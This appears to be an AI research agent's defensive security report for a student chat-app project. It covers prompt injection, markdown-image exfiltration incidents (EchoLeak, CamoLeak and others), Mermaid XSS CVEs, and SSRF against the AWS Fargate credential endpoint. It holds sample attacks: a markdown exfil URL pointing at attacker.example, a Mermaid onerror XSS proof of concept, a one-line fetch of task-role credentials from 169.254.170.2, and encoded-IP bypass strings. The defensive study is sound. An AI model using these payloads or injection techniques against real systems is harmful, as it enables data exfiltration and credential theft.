# Security — prompt injection, SSRF/egress, and the AWS layer

Researched 2026-12-09. Primary-source heavy: NIST PDFs were extracted and read directly (not summarised), AWS doc quotes were verified verbatim, OWASP lists were pulled from the project's GitHub source of record and cross-checked against the landing page.

> **Scope.** Untrusted-file-upload security is in **`research/security-file-upload.md`**. UI sanitisation / DOMPurify is in **`research/ui-rendering.md`**. The Mermaid CVE and CSP material below is **complementary** to those (CVE-level and OWASP-level), not a substitute.

> ### ⚠️ Two claims to re-verify before either goes in a submitted report
> 1. **Executive Order 14434, "Inaugurating the Era of Super Intelligence" (2026-09-29)**, and NIST's consequent systematic rename of "artificial intelligence (AI)" → "super intelligence (SI)" in the SP 2400-102e2026 draft. This is sourced to NIST's own news page and the draft PDF, but it post-dates the assistant's knowledge and is unusual enough that a TA may challenge it. **Check the primary page yourself before citing.**
> 2. **CamoLeak's CVE number is disputed** — see "Declared gaps" at the end. Cite it without a CVE.

---


**Scope note / handoff hygiene:** Per the coordinator's redirect I have **skipped section 2 (untrusted file upload)** and the **UI sanitisation/DOMPurify** ground, which other agents own. I never personally received my file-upload child agent's report, so I am **not reproducing or vouching for any of its findings** — take those from the agent that produced them. What follows is: **§1 prompt injection (my own primary research, deep)**, **§3 SSRF/egress**, **§4 the AWS layer**, **§5 threat model + build-vs-slide**.

Labels: **SOURCE** = primary vendor doc / standard / CVE record / upstream source code · **MEASURED** = published measurement with methodology · **VENDOR** = vendor blog/marketing · **COMMUNITY** = researcher writeup / blog · **DERIVED** = my inference, from what is stated.

All observations made **2026-12-09**.

---

# BOTTOM LINE

1. **Your OWASP citations are out of date before you write them.** The current edition is the **2026** one, published **2026-08-04**, and the numbering changed. Unbounded Consumption moved from LLM10 to **LLM06:2026**; Improper Output Handling moved from LLM05 to **LLM10:2026**. There is also a **separate OWASP Top 10 for Agentic Applications (ASI01–ASI10)**, released 2025-12-09, which is more relevant to your web-search tool than the LLM list. Cite both. [SOURCE]

2. **Do not promise that you mitigated prompt injection. Promise that you bounded its blast radius.** OWASP's own 2026 text says *"no reliable prevention mechanism exists today."* NIST says *"current mitigations do not offer full protection."* UK NCSC says it *"may never be totally mitigated."* And the decisive measurement: Nasr et al. (2025) took **12 recent published defenses**, most of which reported **near-zero** attack success, and achieved **adaptive attack success above 90% for most of them**. A classmate who reads your defense and adapts is exactly that threat model. [SOURCE / MEASURED]

3. **Your single highest-risk feature is not the file upload or the web search — it is the markdown renderer.** I found **19 distinct shipped products** breached through exactly the `![](https://attacker/?data=…)` channel you are about to build. The pattern that matters: **in every case the vendor's fix was a domain allowlist, and in every case the allowlist was then bypassed** — via an expired domain still in the CSP (Salesforce), an open redirect on an allowlisted host (EchoLeak/Teams, ChatGPT/Bing), the vendor's own image proxy (GitHub Camo), or a default-allowlisted domain (Antigravity/webhook.site). **The only fix that held was GitHub's: disable image rendering entirely.** That is also what OWASP LLM10:2026 now recommends. This is your best slide in the whole deck. [SOURCE / COMMUNITY]

4. **Mermaid is an unforced error and you should know this before you ship it.** A per-diagram `%%{init}%%` directive can override `securityLevel` and re-enable `htmlLabels` **from inside the diagram body** — i.e. from model output an injection controls. This is a real shipped CVE with a working PoC (CVE-2026-23630). Separately CVE-2025-54881 is an XSS in Mermaid's **default** configuration. [SOURCE]

5. **On Fargate, IMDSv2 is close to irrelevant and the thing you actually have to defend is undefendable at the network layer.** Your credential-theft target is `169.254.170.2` + `$AWS_CONTAINER_CREDENTIALS_RELATIVE_URI` — an **unauthenticated plain GET**, no token, no PUT, no hop limit. And AWS documents verbatim that **"Security groups do not filter traffic destined to and from … Amazon ECS task metadata endpoints."** I verified both of these myself against AWS docs. Consequence: **no network control stops your fetcher from reading its own task role credentials.** The only two defenses are an in-process deny-by-default fetcher and a task role that is worth nothing. That is a genuinely strong presentation point. [SOURCE — personally verified]

6. **WAF cannot see your SSE response, and your cost model is response-shaped.** Response inspection exists only in the ATP/ACFP rule groups and is *"available only in web ACLs that protect Amazon CloudFront distributions."* With an ALB you have none. WAF counts **requests**; your scarce resource is **slot-seconds**. One request with a large `max_tokens` outspends 10,000 cheap ones and is invisible to a rate-based rule. All output-side abuse control must live in your gateway. [SOURCE / DERIVED]

7. **Two llama-server defaults are actively dangerous and are a one-line fix each** (verified against upstream README): `-n, --predict` defaults to **`-1` = infinity**, and `-to, --timeout` defaults to **3600 s**. Together they are a slot-exhaustion attack with no effort required. [SOURCE]

8. **For the Artillery test, use a WAF `Allow` rule at priority 0 matching a secret header** — `Allow` is terminating, so the rate rule never evaluates. But say out loud in the report that **the test-mode escape hatch is itself an attack surface**, and AND it with an IP set. Also: budget **30–50 s of documented mitigation lag** before blocking kicks in, and Artillery's `config.http.timeout` **defaults to 10 s**, which will wreck an LLM load test if you don't raise it. [SOURCE]

---

# §1. Prompt injection — the headline

## 1.1 Current standards: get the edition right

### OWASP Top 10 for LLM Applications — **2026 edition is current**

Published **2026-08-04**. I pulled the list from the project's own GitHub source of record and cross-checked it against the OWASP landing page; both agree. [SOURCE]

| # | Item |
|---|---|
| LLM01:2026 | Prompt Injection |
| LLM02:2026 | Sensitive Information Disclosure |
| LLM03:2026 | Excessive Agency |
| LLM04:2026 | Supply Chain |
| LLM05:2026 | Data and Model Poisoning |
| LLM06:2026 | **Unbounded Consumption** |
| LLM07:2026 | Misinformation |
| LLM08:2026 | Hidden Context Exposure |
| LLM09:2026 | Vector and Embedding Weaknesses |
| LLM10:2026 | **Improper Output Handling** |

- Source of record: `https://github.com/GenAI-Security-Project/GenAI-LLM-Top10` (`2026/final/`), landing page `https://genai.owasp.org/top-10-for-llm-applications-2026/`, release post `https://genai.owasp.org/2026/08/03/owasp-genai-llm-top-10-2026`.
- **Renumbering trap:** the 2025 edition had `LLM10:2025 Unbounded Consumption` and `LLM05:2025 Improper Output Handling`. Much of the web (and any older notes) still cites those. The three entries you care about are **LLM01, LLM06, LLM10 — all in 2026 numbering.** [SOURCE]

### OWASP Top 10 for Agentic Applications — newer, and more relevant to your tool-calling feature

Released **2025-12-09**; the site labels it the **2026** edition. Landing page `https://genai.owasp.org/top-10-for-agentic-applications-2026/`. [SOURCE]

`ASI01 Agent Goal Hijack` · `ASI02 Tool Misuse` · `ASI03 Identity & Privilege Abuse` · `ASI04 Agentic Supply Chain Vulnerabilities` · `ASI05 Unexpected Code Execution` · `ASI06 Memory & Context Poisoning` · `ASI07 Insecure Inter-Agent Communication` · `ASI08 Cascading Failures` · `ASI09 Human-Agent Trust Exploitation` · `ASI10 Rogue Agents`

**Independent corroboration worth noting:** NIST's own draft (below) enumerates this exact list, which means you can cite the ASI taxonomy with a government cross-reference rather than relying on OWASP alone. For your system, **ASI01 (goal hijack) and ASI02 (tool misuse)** are the two that land. [SOURCE]

### NIST — two documents, and the timing is unusually good for you

**Current final: NIST AI 100-2e2025**, *Adversarial Machine Learning: A Taxonomy and Terminology of Attacks and Mitigations*, **March 2025**, Vassilev, Oprea, Fordyce, Anderson, Davies, Hamin. DOI `10.6028/NIST.AI.100-2e2025`. I extracted the text directly from the NIST PDF rather than trusting a summary. [SOURCE]

> *Nice detail for a Northeastern submission:* co-author **Alina Oprea is Northeastern University**, and she is also on the 2026 draft. Worth a sentence.

**Vocabulary to use (verbatim from the glossary):**
- **indirect prompt injection** — *"A type of PROMPT INJECTION executed through RESOURCE CONTROL rather than through user-provided input as in a DIRECT PROMPT INJECTION."*
- **direct prompt injection** — *"A DIRECT PROMPTING ATTACK in which the attacker exploits PROMPT INJECTION."*
- **availability breakdown** — *"a disruption of the ability of other users or processes to obtain timely and reliable access to an AI system's outputs or functionality."*

**Citable attack IDs** (NIST gives these explicit handles — use them, graders notice): `NISTAML.015` Indirect Prompt Injection · `NISTAML.018` Prompt Injection · `NISTAML.036` Leaking information from user interactions · `NISTAML.039` Compromising connected resources.

**NIST's own honesty, quotable:**
> *"Because current mitigations do not offer full protection against all attacker techniques, application designers may design systems with the assumption that prompt injection attacks are possible if a model is exposed to untrusted input sources."*

And NIST explicitly names your exact exfil channel under `NISTAML.036`: *"Attackers may also be able to exploit features like **markdown image rendering** to exfiltrate data."*

**Draft successor: NIST SP 2400-102e2026 ipd**, same title, **Initial Public Draft, November 2026**. Public comment period **2026-11-09 → 2026-12-18**. [SOURCE — read from the draft PDF directly]

- **This comment window is open on your presentation date (Dec 17).** Saying "the governing taxonomy is in open draft as we present" is a cheap, true, and impressive line.
- It adds a whole **Section 4: Agentic Systems Taxonomy** that AI 100-2e2025 does not have, with new IDs including **`NISTAML.066` Resource Exhaustion** and **`NISTAML.061` Agent Hijacking**.
- Terminology caveat: the draft systematically replaces "artificial intelligence (AI)" with **"super intelligence (SI)"** — so `GenAI` becomes `GenSI`, etc. NIST's news page attributes the rename to **Executive Order 14434, "Inaugurating the Era of Super Intelligence," 2026-09-29**. Flag this in a footnote; the vocabulary shift will otherwise look like a typo. [SOURCE]
- Related: NIST released **draft SI RMF 2.0 (SP 2400-101 ipd) on 2026-12-09** — literally today — as the first update to AI RMF 1.0 (NIST AI 100-1, Jan 2023, functions **GOVERN / MAP / MEASURE / MANAGE**). Backward-compatible, keeps four functions and 72 subcategories, adds focus on agentic and generative systems. Comments due 2027-02-08. [SOURCE]

**`NISTAML.066` is directly about your fetch tool** — verbatim from the draft:
> *"Resource exhaustion [NISTAML.066] attacks craft adversarial inputs that trigger action loops, unbounded tool calls, or long reasoning traces… **Websites have also been observed planting injections that lure AI agents to pages that stream text indefinitely, in an attempt to waste resources or cause timeouts.**"*

NIST's cited source for that is Google's April 2026 study of real prompt injections found in Common Crawl — which confirms the infinite-stream page is a **real, observed, in-the-wild** attack, not a hypothetical. That study's only hard number is a **32% relative increase in the malicious category between Nov 2025 and Feb 2026**; it gives **no total count** (don't invent one). Methodology: pattern match → Gemini classification → manual validation over Common Crawl (2–3 billion pages/snapshot), explicitly non-exhaustive. [MEASURED, with stated limits]

---

## 1.2 Indirect prompt injection: what is actually evidenced

### The core structural claim — cite this, it is the thesis of your whole report

OWASP LLM01:2026, verbatim:
> *"Prompt injection is intrinsic to current generative AI: LLMs make no architectural distinction between instructions and data, and their behavior is stochastic, so **no reliable prevention mechanism exists today**… Defense is therefore **architectural rather than interceptive**. Design the surrounding system on the explicit assumption that the model's instruction boundary will eventually be bypassed."*

UK **NCSC**, *"Prompt injection is not SQL injection"* (2025-12-08) — a government source, and the cleanest framing available: [SOURCE]
> *"Current large language models (LLMs) simply do not enforce a security boundary"* between instructions and data; *"there is only ever 'next token'."*
> *"it's very possible that prompt injection attacks may never be totally mitigated… The best we can hope for is reducing the likelihood or impact of attacks."*
> Reframe it as an **"inherently confusable deputy"** problem, not code injection.
> **The design principle to steal:** *"when an LLM processes information from a party, the privileges it has drops to that of the party."*

That last sentence is the one-line justification for every architectural decision in your report. Use it.

### The three framings worth putting on one slide

| Framing | Source | Content |
|---|---|---|
| **Lethal trifecta** | Willison, 2025-06-16 [COMMUNITY] | (1) access to private data, (2) exposure to untrusted content, (3) ability to externally communicate. Having all three ⇒ exfiltration. *"The only way to stay safe there is to avoid that lethal trifecta combination entirely."* |
| **Agents Rule of Two** | Meta AI, 2025-10-31 [VENDOR] | Same three properties [A] untrusted input, [B] sensitive data, [C] state change / external comms. An agent *"must satisfy no more than two of the following three properties within a session."* All three ⇒ *"should not be permitted to operate autonomously."* |
| **Privilege drop** | NCSC, 2025-12 [SOURCE] | Privileges fall to those of whoever authored the content being processed. |

**Apply it honestly to your system:** your chat service has (2) untrusted content via web-search and upload, and (3) external communication via the markdown renderer. (1) private data = the user's own conversation and any uploaded document. **You will have all three legs the moment you ship those features.** Saying this explicitly, and then showing which leg you cut, is the strongest possible framing for a Defend writeup. [DERIVED]

### What is evidenced to work vs. merely recommended — the honest table

**Read this measurement first.** Nasr et al., *"The Attacker Moves Second: Stronger Adaptive Attacks Bypass Defenses Against LLM Jailbreaks and Prompt Injections"* (arXiv 2510.09023, 2025-10-10, Google DeepMind + collaborators): they evaluated **12 recent defenses** using tuned gradient descent, RL, random search and human-guided exploration. *"the majority of defenses originally reported near-zero attack success rates"*; they achieved *"attack success rate above 90% for most."* [MEASURED]

Willison's corollary, worth quoting: *"in application security 99% is a failing grade."* [COMMUNITY]

| Mitigation | Evidence | Verdict |
|---|---|---|
| **Spotlighting** (delimiting / datamarking / encoding) — Hines et al., Microsoft, arXiv 2403.14720, 2024-03-20 | Reports ASR reduced *"from greater than 50% to below 2%"*, GPT-family, *"minimal impact on task efficacy"*. **Non-adaptive evaluation.** [MEASURED] | **Reduces, does not prevent.** 2% is a failing grade under Willison's standard. OWASP: provenance-marking *"reduces attack success in non-adaptive tests only: an attacker who knows the marking scheme can mimic it."* **Cheap — build it. Do not claim it as a control.** |
| **Instruction hierarchy** — Wallace et al. (OpenAI), arXiv 2404.13208, 2024-04-19 | Abstract claims it *"drastically increases robustness"* incl. to unseen attack types; **no exact percentages on the abstract page**, and it **does not claim full prevention**. [SOURCE] | **Not available to you anyway** — it is a *training-time* intervention baked into a vendor model. You are running open weights. Mention as context, not as a control. |
| **Separate untrusted-content channel / StruQ** (Chen et al., USENIX Sec '25) | OWASP states plainly: *"StruQ was bypassed under adaptive attack (Nasr et al., 2025)."* [SOURCE] | **Known insufficient.** Still worth doing as defence-in-depth; do not present as a boundary. |
| **Detection classifiers / "guardrail" products** | Nasr et al. above. NCSC: be sceptical of products claiming to *stop* prompt injection. Willison: *"You can't solve AI security problems with more AI."* | **Known insufficient, and the most commonly oversold.** Put on the "we know this doesn't work" slide. |
| **Dual LLM / quarantined LLM** (Willison, 2023) | Privileged LLM holds tools and never sees untrusted text; quarantined LLM processes it and returns symbolic references. **Known flaw:** the DeepMind paper showed the quarantined LLM *"can still be manipulated into returning a wrong value, such as an attacker's email address."* [COMMUNITY] | **Structural, real, incomplete.** Good architecture; not a guarantee. |
| **CaMeL** — Debenedetti et al. (Google DeepMind), *"Defeating Prompt Injections by Design"*, arXiv 2503.18813 | Privileged LLM emits a restricted Python dialect run by a custom interpreter; capability tags track provenance and gate tool calls. *"untrusted data retrieved by the LLM can never impact the program flow."* **AgentDojo: 77% of tasks solved vs 84% undefended.** [MEASURED] | **The strongest result in the literature — and the paper itself says *"No, prompt injection attacks are not fully solved."*** Requires users to author security policies; Willison flags **approval fatigue** as the practical failure mode. **Way beyond a one-week build. Cite it as the direction of travel; do not attempt it.** |
| **Design patterns** — Beurer-Kellner et al., arXiv 2506.08837 | Six named patterns with explicit security/utility tradeoffs: **Action-Selector**, **Plan-Then-Execute**, **LLM Map-Reduce**, **Dual LLM**, **Code-Then-Execute**, **Context-Minimization**. Core principle: once untrusted input is ingested, the agent must be constrained so *"it is impossible for that input to trigger any consequential actions."* [SOURCE] | **This is the most directly usable paper for you.** **Plan-Then-Execute** and **Action-Selector** are implementable in a week and map cleanly onto a bounded web-search tool. |
| **Tool-call allowlisting** | Not independently measured as an anti-injection control; it bounds *consequences*, not *success*. NIST endorses *"allowing models to interact with potentially untrustworthy data sources only through well-defined interfaces."* [SOURCE] | **Works as a blast-radius control, which is the only kind that survives.** Build it. |
| **Deterministic mediation in application code** (credentials and state-change capability held outside the model) | OWASP #4; NIST AI 100-2e2025; CISA/Five Eyes joint guidance frame this as a *baseline procurement expectation*. [SOURCE] | **The load-bearing control.** Cheap for you, because your model has almost no privileges to begin with. |

**The sentence to put in the report:** *mitigations that reduce injection success degrade against an adaptive attacker; mitigations that bound blast radius do not.* That distinction is OWASP's own, it is defensible, and it is exactly what a Build→Break→Defend grader is looking for.

### Documented real-world attack patterns to cite

- **Hidden instructions in a fetched page** — the canonical academic reference is Greshake et al., *"Not what you've signed up for: Compromising real-world LLM-integrated applications with indirect prompt injection"* (arXiv 2302.12173), which NIST cites as [146].
- **Injection planted in an uploaded document** — Greshake's *"Inject My PDF: Prompt Injection for your Resume"* (`kai-greshake.de/posts/inject-my-pdf`). Directly on point for your upload feature, and a trivially reproducible class demo.
- **Zero-click via email** — **EchoLeak**, Microsoft 365 Copilot, **CVE-2025-32711** (Aim Labs; arXiv 2509.10540). Bypassed Microsoft's XPIA injection classifier, bypassed link redaction using **reference-style markdown**, and bypassed the CSP via **a Microsoft Teams proxy that the CSP allowed**. Reported Jan 2025, fix rolled out by Jun 2025. [SOURCE]
- **Trusted-surface injection** — attacker posts text into a public issue/ticket; the victim's agent reads it while holding the victim's credentials. (Invariant Labs, GitHub MCP, May 2025.)
- **Infinite-stream resource-exhaustion pages** — observed in the wild, Google/Common Crawl, Apr 2026. **Your web-search tool must have a byte cap and a wall-clock cap on every fetch.** [SOURCE]
- **RAG/corpus poisoning** — PoisonedRAG (Zou et al., USENIX Sec '25): as few as **five poisoned documents** reached roughly **90% attack success** against a knowledge base of millions. [MEASURED]

---

## 1.3 The markdown exfiltration channel — your most demonstrable risk

### The attack

An injection (from a fetched page or an uploaded PDF) instructs the model to emit `![](https://attacker.example/?d=<secret>)`. Your UI renders the markdown, the browser issues the GET, and the conversation leaks. No click required. The user sees a broken image at most.

NIST catalogues this under `NISTAML.036` and cites the original 2023 writeup (Samoilenko, *"New prompt injection attack on ChatGPT web version — markdown images can steal your chat data"*) as reference [323]. [SOURCE]

### The evidence that matters: allowlists keep failing

From Simon Willison's `markdown-exfiltration` tag archive, which collects these systematically — **19 distinct shipped products**. The through-line is what makes this worth presenting: [COMMUNITY, each entry individually attributed]

| Product | Who / when | How the "fix" was defeated |
|---|---|---|
| **GitHub Copilot Chat** ("CamoLeak") | Omer Mayraz, Legit Security; found Jun 2025, fixed **2025-08-14**, disclosed Sep–Oct 2025 | CSP blocked external images — so the researcher pre-generated **signed `camo.githubusercontent.com` URLs via GitHub's own REST API**, one per character, and had Copilot render the secret as "ASCII art". GitHub's own image proxy became the exfil channel. CVSS **9.6**. |
| **Microsoft 365 Copilot** (EchoLeak, CVE-2025-32711) | Aim Labs | Open redirect on an allowlisted `*.teams.microsoft.com` host; reference-style markdown evaded link redaction. |
| **ChatGPT** (`url_safe` bypass, Tenable TRA-2025-06, 2025-03-10) | Bernstein, Matan, Curiel | `url_safe` always permitted `bing.com` links — *"essentially an open redirect as a service."* Tenable: *"A solution has yet to be deployed"* at publication. |
| **Salesforce AgentForce** ("ForcedLeak") | Noma Security, Sep 2025 | CSP still allowlisted `*.my-salesforce-cms.com` — **an expired domain**. Researchers registered it and collected lead data. |
| **Superhuman AI** | PromptArmor, Jan 2026 | *"The root cause was a CSP rule that allowed markdown images to be loaded from docs.google.com."* |
| **Google Antigravity** | PromptArmor; Rehberger, Nov 2025 | `webhook.site` was **allowlisted by default**. Google listed these as "known issues", ineligible for bounty. |
| **Claude Cowork** | PromptArmor, Jan 2026 | Attacker's own API key used to upload to `api.anthropic.com` — an allowlisted domain. |
| **GitLab Duo** | Legit Security, May 2025 | Base64 private MR data in an image URL; a streaming bug bypassed the XSS filter. Fixed by restricting to trusted domains. |
| **Mistral LeChat** ("Imprompter") | Oct 2024 | Gradient-optimised obfuscated prompt → markdown image carrying extracted keywords. Mistral locked down markdown images. |
| **Slack AI** | PromptArmor, Aug 2024 | Slack's response: *"This is intended behavior."* Not fixed. |

**The conclusion to present:** *every one of these vendors tried an allowlist. Every allowlist was bypassed — by an open redirect, an expired domain, a default entry, or the vendor's own proxy. The only fix that has held is GitHub's: stop rendering remote images.*

### The correct fix, with the standard behind it

**OWASP LLM10:2026, Prevention #9, verbatim:**
> *"In client renderers (chat UIs, IDEs, email clients, mobile apps), prevent model output from triggering automatic outbound requests to attacker-controlled endpoints. **Disable auto-rendering of Markdown images, link previews, iframes, and similar elements by default.** Where rendering is required, restrict fetches to an explicit allowlist of origins or proxy them through a server-side fetcher that strips data-bearing query parameters."*

Ranked for you: [DERIVED, grounded in the above]

1. **Do not auto-render remote images.** Render them as an inert, visible placeholder the user must click, showing the full destination hostname. Costs ~30 minutes. **Defeats the entire class.** This is the recommendation.
2. **`Content-Security-Policy: img-src 'self' data:`.** `img-src` *"specifies valid sources of images and favicons"*; if absent it falls back to `default-src`. [SOURCE: MDN] This is a genuine backstop and nearly free — but note honestly that CSP is **exactly what failed** in Salesforce, EchoLeak, Superhuman and CamoLeak. It is a second layer, not the control.
3. **Never add a third-party host to `img-src`.** Every incident above is an instance of this rule being broken.
4. **Apply the same logic to links** (`[text](url)`) — a user-clicked link is a slower version of the same channel — and strip zero-width / tag-block / variation-selector Unicode (OWASP LLM01 #5: `U+E0000–E007F`, `U+FE00–FE0F`, `U+200B/C/D`, `U+2060`) at both ingest and render.

### Mermaid specifically — flag this before you build it

You plan client-side Mermaid rendering of **model-generated** diagrams. Two shipped CVEs make that directly dangerous:

- **CVE-2026-23630** (GHSA-`r4hj-mc62-jmwj`, Docmost, High, published 2026-01-21, patched 0.24.0). Mermaid honours a **per-diagram `%%{init}%%` directive**, so the diagram body can set `securityLevel: "loose"` and `htmlLabels: true` — **turning off the sanitiser from inside the content**. PoC from the advisory: [SOURCE]
  ````
  %%{init: { "securityLevel": "loose", "htmlLabels": true }}%%
  graph TD;
    X["<img src=x onerror=alert(document.domain)>"];
  ````
  **Setting `securityLevel: 'strict'` in your init config is not sufficient if the diagram can override it.** You must strip `%%{init}%%` from model output, or render Mermaid server-side and sanitise the SVG.
- **CVE-2025-54881** (GHSA-`7rqq-prvp-x9jh`, CVSS v4 **5.3**, affects `>=11.0.0-alpha.1 <11.10.0` and `>=10.9.0-rc.1 <10.9.4`; patched **11.10.0** / **10.9.4**). Sequence-diagram labels using KaTeX delimiters reach `divElem.innerHTML = text; // XSS sink, text has not been sanitized`. **This affects the default configuration.** [SOURCE]

**DERIVED recommendation:** if Mermaid is cosmetic rather than graded, cutting it is the highest-value hour you will spend. If you keep it: pin a patched version, strip `%%{init}%%` directives from model output before rendering, and sanitise the produced SVG.

---

# §3. The agentic web-search tool as an SSRF / egress problem

## 3.1 IMDSv2 — what it does, and why it barely matters here

[SOURCE: AWS EC2 User Guide, `instance-metadata-v2-how-it-works.html`]
- PUT to start a session → token → token replayed on GETs. TTL header `X-aws-ec2-metadata-token-ttl-seconds`, max 21,600 s. Requests without a valid token get **401**.
- *"HTTP GET and HEAD methods are allowed… **PUT requests are rejected if they contain an X-Forwarded-For header.**"*
- Default **response hop limit of 1**.
- AWS frames it as defense in depth against *"open firewalls, reverse proxies, and SSRF vulnerabilities."*

**What it blocks:** plain GET-based SSRF (the common shape, and the shape of a URL-fetch tool); proxies that inject `X-Forwarded-For`; off-host reach.
**What it does not block:** a full request-forgery primitive where the attacker controls method *and* headers. **IMDSv2 is a request-shape filter, not an authenticator.** [DERIVED]

## 3.2 On Fargate the target is different — and this is the interesting finding

- *"On ECS Fargate, EC2 instance profiles are not available for containers in your tasks."* [SOURCE: `task-iam-roles.html`] So there is no instance profile to steal.
- **The real target** — I verified this myself at `https://docs.aws.amazon.com/sdkref/latest/guide/feature-container-credentials.html`: [SOURCE]
  > *"SDKs attempt to load credentials from the specified HTTP endpoint **through a GET request**."*
  > *"`AWS_CONTAINER_CREDENTIALS_RELATIVE_URI` … The value is **appended to the default Amazon ECS hostname of `169.254.170.2`**."*
  The `AWS_CONTAINER_AUTHORIZATION_TOKEN` / `..._FILE` variables are documented as belonging to the **`AWS_CONTAINER_CREDENTIALS_FULL_URI`** (EKS Pod Identity) path. **For the ECS relative-URI path AWS documents no token requirement.** Unauthenticated GET.
- **Attack in one line:** model emits `http://169.254.170.2/$AWS_CONTAINER_CREDENTIALS_RELATIVE_URI`, the fetcher GETs it, and the JSON credentials come back inside the tool result for the model to render to the attacker.
- `169.254.170.23` is **EKS Pod Identity**, not ECS (`AWS_CONTAINER_CREDENTIALS_FULL_URI=http://169.254.170.23/v1/credentials`) — and ironically it *does* require a bearer token. Block it anyway; it is inside `169.254.0.0/16`. [SOURCE]
- Task metadata v4 (`ECS_CONTAINER_METADATA_URI_V4`, PV 1.4.0+) authenticates purely by the task ENI's source IP — *"the Amazon ECS container agent can determine which task the container belongs to based on its unique IP address."* No token. That is information disclosure (task ARN, cluster, account ID, image digests), not credentials. [SOURCE]

## 3.3 The punchline: you cannot block this at the network layer

I verified this myself, verbatim, at `https://docs.aws.amazon.com/vpc/latest/userguide/vpc-security-groups.html`: [SOURCE]

> *"Security groups do not filter traffic destined to and from the following:*
> *+ Amazon Domain Name Services (DNS)*
> *+ Amazon Dynamic Host Configuration Protocol (DHCP)*
> *+ **Amazon EC2 instance metadata***
> *+ **Amazon ECS task metadata endpoints***
> *+ License activation for Windows instances*
> *+ Amazon Time Sync Service*
> *+ Reserved IP addresses used by the default VPC router"*

Both halves of the question answered by one list: **(a)** a zero-egress SG will not break your task's metadata access, and **(b)** an SG **cannot** block `169.254.170.2`.

And you cannot `iptables` it away on Fargate either: *"No privileged containers or access"*, *"Limited access to Linux capabilities… `CAP_SYS_ADMIN` and `CAP_NET_ADMIN`, are restricted."* [SOURCE: `fargate-security-considerations.html`] The host-side mitigations AWS *does* document — `ECS_AWSVPC_BLOCK_IMDS` and the `DOCKER-USER` iptables DROP — are **EC2-launch-type only and target `169.254.169.254`, not `.170.2`**. [SOURCE]

**State this plainly in the presentation:** *on Fargate there is no network control — not security groups, not NACLs, not Network Firewall (it never sees link-local), not iptables — that stops a process inside the task from reading its own task-role credentials. The only controls are in application code and in the IAM policy.* That is a sharp, correct, non-obvious finding.

## 3.4 The blocklist (normative: RFC 6890 + IANA special-purpose registries)

`0.0.0.0/8` "This host on this network" (RFC 1122) · `10.0.0.0/8` (RFC 1918) · `100.64.0.0/10` **CGNAT** (RFC 6598) · `127.0.0.0/8` · `169.254.0.0/16` (RFC 3927) · `172.16.0.0/12` · `192.0.0.0/24` · `192.168.0.0/16` · `224.0.0.0/4` · `::1/128` · `::/128` · `::ffff:0:0/96` IPv4-mapped · `fc00::/7` (RFC 4193) · `fe80::/10` · `ff00::/8` · `64:ff9b::/96`, `64:ff9b:1::/48` NAT64. Plus named targets `169.254.169.254`, `fd00:ec2::254`, `metadata.google.internal`, `169.254.170.2`, `169.254.170.23`. [SOURCE: RFC 6890; OWASP SSRF Prevention Cheat Sheet]

**OWASP's normalisation rule, the step people skip:** unmap IPv4-mapped and NAT64 forms *before* comparing, so `::ffff:169.254.169.254` cannot slip past an IPv4 check. [SOURCE]

**Why string matching fails** — `inet_aton(3)` accepts `a.b.c.d`, `a.b.c`, `a.b`, and bare `a`, each part in decimal, **octal (leading `0`)** or **hex (leading `0x`)**. [SOURCE: man7.org] So these are all the same host: `2852039166`, `0xA9FEA9FE`, `0251.0376.0251.0376`, `127.1`, `0x7f.1`, `2130706433`, and bare **`0`** (→ `0.0.0.0`, the most-missed bypass). **Never validate the string; validate the `sockaddr` your resolver returned.**

## 3.5 DNS rebinding and redirects

**Rebinding/TOCTOU:** validate hostname → hand hostname to the HTTP client → client re-resolves → attacker's 0-TTL record now answers `169.254.170.2`. OWASP, verbatim: *"Domain allowlisting alone does not prevent DNS rebinding."* Fix: **resolve once → validate the returned IPs → connect to the pinned IP, keeping the original hostname for `Host`, TLS SNI and certificate verification** — and repeat at every redirect hop. [SOURCE]

**Client defaults you must know:** [SOURCE]

| Client | Follows redirects by default? | Max |
|---|---|---|
| Python `requests` | **Yes**, all verbs except HEAD | 30 |
| Python `httpx` | **No** (`follow_redirects=False`) | — |
| Node `undici.request` | **No** (`maxRedirections` default `undefined`) | — |
| Node global `fetch` | **Yes** (WHATWG `redirect: "follow"`) | per spec |
| `axios` | **Yes** | 21 |

- `undici` is the one with a real pinning hook: `ClientOptions.connect` accepts a custom `(options, callback)` connector — the correct place to validate, because you see the resolved target before the socket exists. [SOURCE]
- **Node never calls the `lookup` hook when the host is an IP literal** — `http://169.254.170.2/…` skips your check entirely. Validate at the **connector**, not the resolver. [COMMUNITY, consistently reported]
- `requests`/`urllib3` have **no supported pinning API**; every approach is a hand-rolled `HTTPAdapter`. Known traps: rewriting the URL host to the IP breaks SNI/cert validation; `init_poolmanager`-only patches leave the proxy path unpinned; redirects re-enter the unpinned path. [COMMUNITY]
- **Correct pattern:** disable redirects, then loop manually — for each `3xx`, re-run the *entire* pipeline (parse → allowlist → resolve → CIDR check → pin) on the `Location`, cap hops at 3–5, reject any scheme downgrade.

## 3.6 Infrastructure egress — what AWS actually recommends

From AWS's own networking best-practices guide (`aws.github.io/aws-networking-best-practices/security/outbound/`), in its stated preference order: [SOURCE]
1. **Security groups** — *"Remove the default allow-all outbound rule."*
2. **VPC endpoints** — *"The most secure outbound traffic is traffic that never reaches the internet."*
3. **Route 53 DNS Firewall** — *"the first egress control you should deploy in every VPC."*
4. **AWS Network Firewall** — backstop, deploy after DNS Firewall.
- **NAT gateway *"is the egress path, not a filter."***
- AWS now positions its managed NAT/Proxy firewall as *"replacing a self-hosted Squid or other forward-proxy fleet."*

**Network Firewall's SNI trap, and the fix** — this detail is worth a slide: *"Network Firewall doesn't pause connections to do out-of-band DNS lookups. It uses the SNI or host header, not the IP addresses."* A forged `Host`/SNI walks straight through a naive domain allowlist. AWS's remedy is the **`AWS_ROUTE_53_RESOLVED_DOMAIN`** target type: *"If a client sets the Host header to an allowed domain but connects to an IP address that was never resolved for that domain, the check fails and the connection isn't allowed."* Trap: an allowlist whose only target type is `AWS_ROUTE_53_RESOLVED_DOMAIN` is **additive** and adds no default drop — only `TLS_SNI` / `HTTP_HOST` do. [SOURCE]

## 3.7 Cheapest demonstrable posture, ranked by protection ÷ effort

| # | Control | Effort | What it stops | Verdict |
|---|---|---|---|---|
| 1 | **Starve the task role** — remove every permission the task doesn't need | ~15 min | Makes §3.2 credential theft *boring*. **The only control that survives total gateway compromise.** | **Do first. Highest ratio.** |
| 2 | **Deny-by-default URL allowlist** — exact host match (not suffix), `https` only, port 443, no userinfo, no IP literals | ~2 h | Essentially everything classmates will try. Demo: 20 payloads → all rejected. | **Do. Best demo-per-hour.** |
